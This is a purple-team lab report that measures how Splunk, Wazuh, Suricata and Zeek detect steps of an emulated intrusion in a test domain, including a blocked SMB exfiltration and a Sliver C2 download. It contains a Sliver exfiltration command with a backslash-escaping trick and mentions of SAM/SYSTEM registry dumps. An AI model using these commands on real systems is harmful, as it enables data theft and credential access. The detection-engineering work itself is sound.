The first is that **an archive sitting beside the files it archives is not a backup**, password
or no password: same directory, same disk, same machine. What protects these ten files is a
copy somewhere else, which the move to Kali recorded two paragraphs down now provides. The
second is a note this lab should want on record: a password passed inline to a command line is
readable by anyone who can read the shell history on that host. For the conventional password
used on malware sample archives that is the point rather than a flaw, and for anything else it
would be a credential leak with no indication that it had happened.

The ten hashes above were re-taken on the host in a later session and match this table **10 of
10**, with 7-Zip's own scan of the directory independently reporting 10 files and 38,349,105
bytes.

**Carried to Kali and verified across the move.** The analysis owed below has to happen off
Windows, since decrypting a wrapped quarantine resource on the host would hand the implant back
to the scanner that took it. The route was a VMware shared folder again, read from the Kali
guest. Reading that VM's `.vmx` before copying anything was worth the minute: it carries two
shares, `sharedFolder0` pointing at `C:\Users\Slim\OneDrive\Documents\shared folder` and
`sharedFolder1` at `D:\Evidence`, and only the second has `enabled = "TRUE"`. Had the first been
the live one, staging an implant through it would have uploaded it to a personal cloud account.

The move checks out end to end. The archive's SHA256 is identical on the host and on Kali.
Extracting it there with 7-Zip 26.05, against the 25.01 that wrote it, returns
`Everything is Ok` over 10 files and 38,349,105 bytes, and all ten values match the table above
**by path, not merely as a set**. That distinction is worth naming: a set comparison would have
passed an earlier draft of this table in which one row carried another row's hash ending, and it
was a path-wise check that caught it.

Two notes on the share rather than on the copy. `sharedFolder1.writeAccess` is `TRUE`, so the
attacker box can write to the host-side copy, which is why the working copy was pulled off the
share into the guest rather than operated on in place. And `sharedFolder1.expiration` is
`session` where the OneDrive entry's is `never`, so this share is not durable and will not
survive a power cycle. The evidence now exists twice on two disks, which is what was wanted; the
path between them does not persist, which is fine as long as nobody counts on it.

The transfer went host-ward over a VMware shared folder rather than across the network, which
was chosen for a reason worth recording: a 35 MB copy to another host would have crossed the
`#15` threshold and sat in the index looking like an exfil. Shared folders move
through VMware Tools rather than the virtual NIC, so this should have written no Zeek records at
all - argued from how the transport works, not confirmed against conn.log.

**What is inferred and what is measured.** The sizes, hashes and counts above are measured. The
mapping from blob to artefact is **not**, and "by size" would overstate even that. `update3.exe`
on THEPUNISHER is **34,848,768** bytes and the `9E` resource is **35,112,128**, so the two do not
match: they differ by **263,360 bytes**, 0.76%, which is consistent with a quarantine envelope
wrapped around an original but is not identity. The delta is not a multiple of the 8,192-byte
unit either file sits near, so no clean structural story is claimed for it. The attribution also
stacks two unverified links rather than one: the resource is taken to wrap `OneDriveUpdater.exe`,
whose size was never recorded before Defender took it, and `OneDriveUpdater.exe` is taken to be a
copy of `update3.exe`. What carries the claim is the remediation record and that one consistent
delta, not inspection. Defender's quarantine resources are RC4-wrapped, so
confirming which is which means parsing the `Entries` record, and that is Linux-side work - doing
it on the host would simply hand the decrypted implant back to the scanner that took it.

Two things are owed from this:

- parse the `Entries` record and confirm the blob mapping
- compare `C:\Temp\update3.exe` against the copy in Kali's `/home/kali/serve/` **by hash**. The
  claim above that they match rests on filename and byte count, which is not identity, and two
  Sliver builds can agree on both. Until that is run, the host copy may be the only authentic one.

## Phase 11 - SMB Exfil Attempt (Blocked by a Local Host Firewall Rule) - measured 4 Dec 2026, mechanism measured 15 Dec 2026

**Technique.** `copy` to `\\SPIDERMAN\BenignShare` from THEPUNISHER frankcastle session. The block is
the **local** rule `Block-THEPUNISHER-SMB` on SPIDERMAN: Inbound, Block, Enabled, `LocalPort 445`,
`RemoteAddress 192.168.182.137`, `PolicyStoreSource: PersistentStore`, `PolicyStoreSourceType: Local`.

> **Four errors corrected on 15 December.** This paragraph previously read *"Firewall GPO
> `MARVEL-Firewall-Baseline` rule `Block-SPIDERMAN-SMB` blocks outbound TCP 445 from THEPUNISHER to
> SPIDERMAN."* Every clause of that was wrong. The rule is `Block-THEPUNISHER-SMB`, not
> `Block-SPIDERMAN-SMB`; those two are a mirrored pair and the other one covers the opposite
> direction. It is **inbound on SPIDERMAN**, not outbound on THEPUNISHER. It is **local**, not
> delivered by policy. And `MARVEL-Firewall-Baseline` **does not exist**: `Get-GPO -All` on HYDRA-DC
> returns five GPOs (`Disable Windows Defender`, `SOC_Visibility`, `Default Domain Policy`, `Default
> Domain Controllers Policy`, `IPv6-Prefer-IPv4`) and that is not one of them. The mirrored rule
> `Block-SPIDERMAN-SMB` does exist, on THEPUNISHER, with `RemoteAddress 192.168.182.138` and
> `LocalPort 445`, and it has no role in this phase.

**The mechanism is dual, and only half of it was designed.** The two address families are closed by
two different paths:

| Family | What refuses the SYN |
| ------ | -------------------- |
| IPv4 | `Block-THEPUNISHER-SMB` matches on `192.168.182.137`. Windows Firewall evaluates Block before Allow, so it wins. |
| IPv6 | That rule is scoped to an IPv4 address and **cannot** match. No allow rule matches either, because all 17 `File and Printer Sharing` inbound rules are disabled, so the SYN falls through to `DefaultInboundAction: Block`. |

Measured on SPIDERMAN, 15 December: of every rule touching port 445, exactly two are enabled -
`Block-THEPUNISHER-SMB` (Block) and `Allow-DC-SMB` (Allow). The rest are Allow and disabled: `File
and Printer Sharing (SMB-In)` x3, `Netlogon Service (NP-In)`, `Remote Service Management (NP-In)`
x2, `Remote Event Log Management (NP-In)` x2. Every enabled inbound Allow with `LocalPort Any` is
application-scoped (Store apps, Remote Assistance, Wi-Fi Direct) and reaches no SMB service.
`DefaultInboundAction` is `Block` on all three profiles.

Same outcome, two paths, and [the fix recorded in bundle 3b](coverage-matrix-2-hardening.md#the-fix-and-what-it-preserves) is what
closed the second one. **That section's reasoning is now measured and correct**: disabling `File and
Printer Sharing` is scoped to the *service* rather than to an address, so it covers both families by
construction. Only the rule names around it were wrong.

**The block predates this phase by nearly four weeks.** The first record in SPIDERMAN's
`pfirewall.log`, written 10 November at 15:50:45, is `DROP TCP 192.168.182.137 192.168.182.138 59963
445 52 S ... RECEIVE` - the same geometry as phase 11. Inbound 445 from THEPUNISHER was therefore
already refused on 10 November. **Which of the two paths carried IPv4 on 4 December is not
determinable**: the rule state was measured on 15 December, and no policy modification time can date
it, because the rules are local.

**Execution.** Sliver `execute -o` with 4-backslash encoding to bypass Sliver backslash stripping (2 backslashes become 1 after Sliver strips them):

```
copy C:\Users\frankcastle\Desktop\secret_data.txt \\\\SPIDERMAN\BenignShare\
```

Result: `0 file(s) copied. The network path was not found.`

**Firewall block confirmed.** No SMB connection established. The rule worked as designed.

### Two instruments, measured 15 December, agreeing packet for packet

The Zeek prediction in this section was written as *"would appear"*. It was run on 15 December
against the 4 December data and it holds, with the full conn.log columns rather than the first
twelve:

| `_time` | `orig_p` | `duration` | `history` | `orig_pkts` | `resp_pkts` | `conn_state` |
| ------- | -------- | ---------- | --------- | ----------- | ----------- | ------------ |
| 18:25:41.859 | 56445 | 3.162310 | `S` | **3** | 0 | `S0` |
| 18:25:42.984 | 56476 | 3.239176 | `S` | **3** | 0 | `S0` |
| 18:25:49.027 | 56445 | `-` | `S` | **1** | 0 | `S0` |
| 18:25:50.323 | 56476 | `-` | `S` | **1** | 0 | `S0` |
| 18:25:57.120 | 56445 | `-` | `S` | **1** | 0 | `S0` |
| 18:25:58.425 | 56476 | `-` | `S` | **1** | 0 | `S0` |

`resp_pkts = 0` on all six is the strong form of `S0`: not merely no SYN-ACK, but **no packet of any
kind came back**. That rules out SPIDERMAN answering and THEPUNISHER discarding the answer.
Independently, `LocalPort 445` on the blocking rule could not have matched a SYN-ACK anyway, since
one would arrive on the ephemeral port 56445.

SPIDERMAN's own firewall log covers the same event from the host side. Ten `DROP TCP ... RECEIVE`
records to port 445, five per family, re-queried on 15 December over a window four times wider
(18:20 to 18:30) with no additional records found, so the count of ten is complete rather than
truncated:

| Family | `sport` | Seconds | Gaps |
| ------ | ------- | ------- | ---- |
| IPv4 | 56445 | 18:25:42, 43, 45, 49, 57 | 1, 2, 4, 8 |
| IPv6 | 56476 | 18:25:43, 44, 46, 50, 58 | 1, 2, 4, 8 |

**Zeek's `3 + 1 + 1` packets per family is exactly the five firewall records per family.** Neither
instrument missed anything. This is the only event in v4 corroborated at packet granularity by a
host-side control log and an independent network sensor at once.

### Neither count is a count of attempts

The gaps are `1, 2, 4, 8`, the source port is constant, and on the 15 December control the TCP
sequence number was constant too. That is **one connection attempt per address family**, retransmitting
a SYN five times, not five attempts. The same signature was reproduced deliberately on 15 December
from THEPUNISHER to SPIDERMAN on 445: `sport 49767`, sequence `378537247` on all five, at `15:59:45`,
`:46`, `:48`, `:52` and `16:00:00`.

So the two instruments carve one event three different ways:

| Reading | Count per family | What it actually counts |
| ------- | ---------------- | ----------------------- |
| Firewall log | 5 | packets |
| Zeek conn.log | 3 | flows, after its attempt timeout splits the sequence |
| Reality | **1** | connection attempts |

Zeek split the sequence because the gap before the fourth SYN exceeded its attempt timeout; the gap
was about four seconds, which is consistent with the default `tcp_attempt_delay` of five, though
that setting was not read. **Any figure in this matrix derived from counting firewall records or
conn.log rows as "attempts" is inflated by a factor of five or three respectively**, and a reader
who takes "ten records" for "ten attempts" is wrong by an order of magnitude.

**Alerting.** No Splunk rule reads connection-state anomalies on internal SMB traffic, so the blocked
attempt is logged twice over and alerted on neither. `conn_state` appears in the repository only at
`detections/sigma/v3_ndr.yml:95`, a Sigma rule never converted to a saved search. (Since 28 December 2026 it has a Splunk
version, [which does not filter on the state](coverage-matrix-5-after-the-runs.md#the-other-rules-over-60-days).)

**Phase 11 verdict.**

| Cell | Result | Mark |
| ---- | ------ | ---- |
| Local host firewall rule (`Block-THEPUNISHER-SMB`, inbound on SPIDERMAN) | Blocks successfully; `copy` returns "The network path was not found"; 0 files transferred; one attempt per address family, five SYNs each, `resp_pkts 0` on every Zeek flow; Sliver backslash stripping exposed as artifact (must use 4 backslashes in `execute` to get 2 on target) | M |
| `#15` Large Outbound Transfer | Silent - correct; SMB blocked before data leaves THEPUNISHER | M |

## Phase 12 - C2 Exfil via Sliver MTLS Download - measured 4 Dec 2026

**Technique.** Sliver `download` command over persistent MTLS channel (port 443) to Kali C2 (192.168.182.133). Two files:

- `ntoskrnl.exe` from SPIDERMAN `C:\Windows\System32` via SYSTEM session `3c67a8c9` - 10,859,424 bytes (10.3 MB)
- `secret_data.txt` from THEPUNISHER `C:\Users\frankcastle\Desktop` via frankcastle session `43eabd96` - 5,242,880 bytes (5 MB)

**Zeek telemetry.** `sourcetype=zeek source="*/conn.log"`. 192.168.182.137 (THEPUNISHER) sends 60-83 MB per 10-minute bucket to 192.168.182.133:443 throughout the session. Fields `orig_bytes`, `resp_bytes`, `duration` are not extracted by the Zeek forwarder configuration; rule `#15` compensates with a positional `rex` on `_raw`.

Attribution query (per-destination, 4-hour window, benign ports excluded):

| resp_h | resp_p | Total | MB |
| ------ | ------ | ----- | -- |
| 192.168.182.133 | 443 | 1,780,681,765 bytes | **1,698 MB** |
| 192.168.182.131 | 9997 | 37,987,610 bytes | 36 MB |

One internal destination receives 1,698 MB - unambiguous C2 signal in attribution.

**Rule `#15` - fires, but on every bucket.**

| `_time` | orig_h | MB out | dest_ips | Ports |
| ------- | ------ | ------ | -------- | ----- |
| 17:30 | 192.168.182.137 | 77.83 | 192.168.182.133, 98.66.133.184 | 443 |
| 17:40 | 192.168.182.137 | 72.07 | 192.168.182.133, 20.184.175.9 | 443 |

Rule fires on 25 of 25 buckets for THEPUNISHER. Firing is driven by the persistent Sliver MTLS beacon (60-83 MB/10 min of cumulative C2 traffic), not by the specific file downloads. The 5 MB `secret_data.txt` is below the 10 MB/10 min threshold and is undetectable at the current threshold level. The 10.3 MB `ntoskrnl.exe` from SPIDERMAN does not appear as a standalone bucket - the persistent MTLS connection accumulates bytes across the entire session and Zeek writes the final conn.log entry only at connection teardown.

**Comparison with v3 (CASE-06).** In v3, exfil was 15 MB and 55 MB via HTTP PUT on port 8080 - visible as distinct large flows within a 10-minute window. In v4, Sliver MTLS downloads ride a persistent port 443 connection alongside continuous C2 traffic. The rule fires on both but for different reasons: v3 fires on the transfer; v4 fires on the channel. (Corrected 28 December 2026: the two transfers are from the before run of 6 November, on ports 8080 and 8081, and not from v3. The comparison is between the before run and step 7.)

**Phase 12 verdict.**

| Cell | Result | Mark |
| ---- | ------ | ---- |
| `#15` Large Outbound Transfer | Fires continuously; 25 of 25 buckets for THEPUNISHER exceed 10 MB threshold; firing driven by persistent Sliver MTLS beacon, not by specific file download; attribution query isolates 192.168.182.133:443 at 1,698 MB total - the C2 IP is the dominant destination by ~~three orders of magnitude~~ a factor of 47 (corrected 28 December 2026); individual file downloads not distinguishable from channel noise in conn.log | M |

## Wazuh, Suricata, Zeek - step-7 phases (8-12) - measured 4 Dec 2026

**Query run:**

```spl
index=main sourcetype=wazuh earliest=-6h
| stats count by rule.id rule.description agent.name
| sort -count
| head 30
```

**Top attack-correlated Wazuh rules (non-noise):**

| rule.id | description | agent | count | Phase |
| ------- | ----------- | ----- | ----- | ----- |
| 92052 | Windows command prompt started by an abnormal process | SPIDERMAN | 144 | 8 |
| 92031 | Discovery activity executed | SPIDERMAN | 86 | 8 / 9b |
| 92032 | Suspicious Windows cmd shell execution | SPIDERMAN | 59 | 8 |
| 92039 | A net.exe account discovery command was initiated | SPIDERMAN | 50 | 8 / 9b |
| 92205 | Powershell process created an executable file in Windows root folder | SPIDERMAN | 24 | 8 |
| 92217 | Executable dropped in Windows root folder | HYDRA-DC | 28 | unattributed |
| 92213 | Executable file dropped in folder commonly used by malware | SPIDERMAN | 17 | 8 |
| 61104 | Service startup type was changed | SPIDERMAN | 11 | 8 |
| 92039 | A net.exe account discovery command was initiated | THEPUNISHER | 10 | 9b |
| 92052 | Windows command prompt started by an abnormal process | THEPUNISHER | 10 | 9b |
| 92031 | Discovery activity executed | THEPUNISHER | 20 | 9b |

**Noise excluded from analysis:** `60602` (20,952 app errors THEPUNISHER - ~~Sliver/SharpKatz crash artifacts~~ most likely [its corrupt resource database](coverage-matrix-5-after-the-runs.md#thepunishers-resource-database-was-corrupt-during-the-whole-project), corrected 28 December 2026), `67027` (process created, 9k+ across all hosts, too broad), `60106`/`60137` (logon/logoff).

**Phase 8 (SPIDERMAN SplunkForwarder escalation + credential dump):**

`92052` fires 144 times on SPIDERMAN - `splunkd.exe` spawning `cmd.exe` is not normal Splunk behaviour; Wazuh catches it as "command prompt started by abnormal process". `92032` (suspicious cmd, 59) and `92205` (PS created exe in root, 24) also fire from the same escalation chain. `92213` (exe in malware folder, 17) fires when `svc_update.exe` is staged in `bin\`. `61104` (service startup type changed, 11) fires when the SplunkForwarder scripted-input stanza triggers service changes. Five Wazuh rules fire from a single privesc chain, all on SPIDERMAN.

The credential dump itself (VSS + reg save SAM) does not produce a dedicated Wazuh rule in this run - `reg.exe` is not in the top 30 as a distinct rule. `92031` (discovery, 86) is too broad to attribute specifically to the dump vs recon commands.

**Phase 9b (THEPUNISHER reg save):**

`92031` THEPUNISHER (20) and `92039` THEPUNISHER (10) cover the net.exe recon commands run before the SAM dump. `reg save HKLM\SAM` and `reg save HKLM\SYSTEM` are visible in Sysmon EventCode=1 but no Wazuh rule in this run fires specifically on `reg save` credential access - the counts are merged into generic discovery rules.

**Phase 10 (Scheduled Task Persistence):**

No Wazuh rule for `Register-ScheduledTask` appears in the top 30. The 4698 security event (task scheduled) is ingested by Wazuh but no built-in or custom rule in this estate fires on it. Splunk `#9` fires; Wazuh is silent.

**Phase 11 (SMB exfil - blocked by a local host firewall rule):**

A local rule on SPIDERMAN blocks inbound TCP 445 at the network layer. No process or registry telemetry reaches Wazuh. Silent across all agents - correct, control erases the signal.

**Phase 12 (C2 exfil via Sliver MTLS download):**

Sliver `download` runs inside the persistent MTLS channel. Files are written to Kali (`/home/kali/serve/`), not to any Windows host. No executable drops, no process creation, no registry change on the Windows side. Wazuh is silent.

**Suricata (all phases 8-12, same run):**

1,195,314 events in 6 h. All `tls` and `flow` event types to 192.168.182.133:443. `alert.signature` column is empty for every row - no signatures fired. Sliver MTLS is fully encrypted on port 443; Suricata records the connection metadata but has no rule that matches the traffic pattern. No `fileinfo` events (unlike ~~v3~~ the before run's HTTP PUT which produced `fileinfo` + `http` event types). Suricata is silent across all five phases.

**Zeek NDR (all phases 8-12):**

Zeek conn.log and ssl.log capture all MTLS traffic. Rule `#15` fires on volume (25/25 buckets for THEPUNISHER). No Zeek-specific alert rule fires for privilege escalation, credential access, or task creation - Zeek sees Layer 4/5; host-layer events are outside its scope. The Phase 11 blocked attempt is recorded as state `S0` in conn.log to 192.168.182.138:445 - [measured on 15 December](#two-instruments-measured-15-december-agreeing-packet-for-packet), six flows, `resp_pkts 0` on every one; no shipped rule reads conn-state anomalies on internal SMB.

**Layer verdict table - phases 8-12:**

| Phase | Splunk | Wazuh | Suricata | Zeek |
| ----- | ------ | ----- | -------- | ---- |
| 8 SPIDERMAN priv-esc + cred dump | `#10` N/E (priv gap); no rule on SplunkForwarder abuse | 5 rules fire (92052/92032/92205/92213/61104) - escalation chain visible | silent | conn.log only, no alert |
| 9b SAM dump THEPUNISHER | `#7` measured; not in top 30 for Wazuh | 92031/92039 fire (recon); no specific reg-save rule | silent | conn.log only, no alert |
| 10 Persistence | `#9` fires | silent (no 4698 rule in top 30) | silent | conn.log only, no alert |
| 11 SMB exfil (blocked) | `#15` silent - correct | silent - control erases signal | silent | S0 conn.log, no alert |
| 12 C2 exfil MTLS | `#15` fires continuously on beacon | silent - no host artefacts | silent | conn.log volume only, no alert |

> **Corrected 26 December 2026, three points.** Every "silent" in the Suricata column is
> [not measurable](coverage-matrix-5-after-the-runs.md#suricata-has-never-had-a-signature-loaded), because no signature was loaded. `92213` is
> [not evidence of an implant](coverage-matrix-5-after-the-runs.md#92213-at-level-15-is-powershell-starting-not-the-implant) until its file names are read, so the escalation chain above rests on
> the other four rules. And a custom rule for `4698` does exist: `100210` looks for a download cradle, which
> step 7's task did not have, and it fired on 6 November and [in step 9](coverage-matrix-5-after-the-runs.md#wazuh-in-step-9-two-rules).
>
> **A fourth, 28 December 2026.** A built-in rule for `4698` exists as well: `60228`, at level 4, for every one of them. One row
> does not reach a list of the thirty most frequent, and whether it was written for step 7's task was not looked up.

**Notable asymmetry.** Wazuh catches the SPIDERMAN escalation that Splunk misses entirely (no shipped rule covers `splunkd` spawning `cmd.exe`). Splunk `#9` catches the persistence that Wazuh misses (~~no built-in Wazuh rule for 4698~~ its built-in rule has level 4, see the note above). Both layers are silent on Phase 12 - the detection gap there is the persistent MTLS channel, not a gap in any single layer.

## The alert history of 4 to 6 December, read 28 December 2026

Step 7's verdicts come from running each search again. What the scheduled rules did on their own in those days had not
been read, as it had been [for the first column](coverage-matrix-1-before.md#the-alert-history-which-this-column-should-have-read-first).

```
index=_internal sourcetype=scheduler savedsearch_name="Purple*" fired>0
    earliest="12/04/2026:00:00:00" latest="12/07/2026:00:00:00"
| rex field=sid "_at_(?<slot>\d+)_"
| eval late_min=round((_time-slot)/60,1), ran=strftime(_time,"%m-%d %H:%M"), slot=strftime(slot,"%m-%d %H:%M")
| table ran slot late_min savedsearch_name result_count
| sort ran
```

26 runs raised an alert. Eight of them are pipeline rules. The other 18:

| Rule | Alerted | Step 7 says |
| ---- | ------- | ----------- |
| `#6` Spray Success | 4 Dec 00:50; 6 Dec 14:46 with four rows | ✓ fires, on the spray of 00:41. No attack ran on 6 December, see below |
| `#4` Kerberoasting User-SPN | 4 Dec 02:40 | ✓ fires, on the roast of 02:34:54 |
| `#2` C2 Beacon | 4 Dec 03:30, 15:50, 18:10 | ✓ fires |
| `#14` JA4 | 4 Dec 03:30 with one pair of hosts, 14:50 with two; 5 Dec 19:40 | fires, on reconnects |
| `#7` SAM Hive Dump | 4 Dec 14:50, 17:30, 17:50, 18:00 | ✓ fires |
| `#9` Scheduled Task | 4 Dec 18:20 | ✓ fires, on the task of 18:17:16 |
| `#10` LSASS Access | 4 Dec 16:30; 5 Dec 19:40, 21:30; 6 Dec 14:50 | blocked or silent on both hosts. None of the four is the attack, see below |
| `#3`, `#5`, `#11` | none | ✗ silent |

**The alerts agree with the column.** Each scheduled rule that step 7 marks as firing raised an alert that day, and the
three that it marks silent raised none. `#12`, `#13` and `#15` were not scheduled yet.

**`#10` alerted four times, and never on the attack.** The reads behind it:

```
index=main EventCode=10 TargetImage="*lsass.exe"
    GrantedAccess IN ("0x1438","0x143a","0x1f0fff","0x1f1fff","0x1f2fff","0x1f3fff","0x1fffff")
    earliest="12/04/2026:16:00:00" latest="12/07/2026:00:00:00"
| eval at=strftime(_time,"%m-%d %H:%M:%S")
| stats count values(at) as at by host SourceImage GrantedAccess
```

156 reads, every one at `0x1fffff`, and none on THEPUNISHER. 42 are from `csrss.exe`, `wininit.exe` and
`wazuh-agent.exe`, which the rule already left out. The other 114 account for every row it returned:

| Alert | Rows | What was behind it |
| ----- | ---- | ------------------ |
| 4 Dec 16:30 | 1 | `Sysmon64.exe` on SPIDERMAN at 16:25:55 |
| 5 Dec 19:40 | 1 | the same program on SPIDERMAN, at 21:32:02 the evening before |
| 5 Dec 21:30 | 2 | `Sysmon64.exe` on HYDRA-DC at 21:27:18, and the row above again |
| 6 Dec 14:50 | 112 | 110 from an installer on SPIDERMAN, `D:\setup.exe` and `msiexec.exe`, between 06:20 and 07:04. The other two are `Sysmon64.exe` |

The first three are the false positive that the rule leaves out since 26 December. The fourth is new, and still in: an
installer is not among the ten programs on the list. It is better left there, because attackers use `msiexec.exe` as
well. It was VMware Tools, version 13.0.1.0, being repaired that morning because copy and paste had stopped working after
restarts. The installer's own events name it from 07:04:10 and report it reconfigured, with success, at 07:05:16. They
cover the last of three runs. The two before it, at 06:20 and 06:51, left nothing under that name, and are most likely the
same installer, started and not finished.

**An alert can come a day late.** The read of 21:32:02 fell in the 24 hours in which the rule was quiet about that
program on that host, since it had alerted at 16:30. It was reported at 19:40 the next day, 22 hours after it happened.
`#14` alerted in the same minute, most likely on connections of the same evening.

**No alert came from an old slot.** Each of the 26 runs had its own, at most 14.4 minutes late, so what
[CASE-09](investigations/CASE-09-a-stale-alert-suppressed-a-live-one.md) found on 9 November is not in these days.

**Two things are left open.** `#2` and `#14` alerted at 03:30, ten minutes before the start that
[phase 5](#phase-5---sliver-c2-implant-2--fires--14-fingerprint-holds-threshold-slipped-by-the-session) records, so
something was connecting before it. And the four rows of `#6` on 6 December were not read.
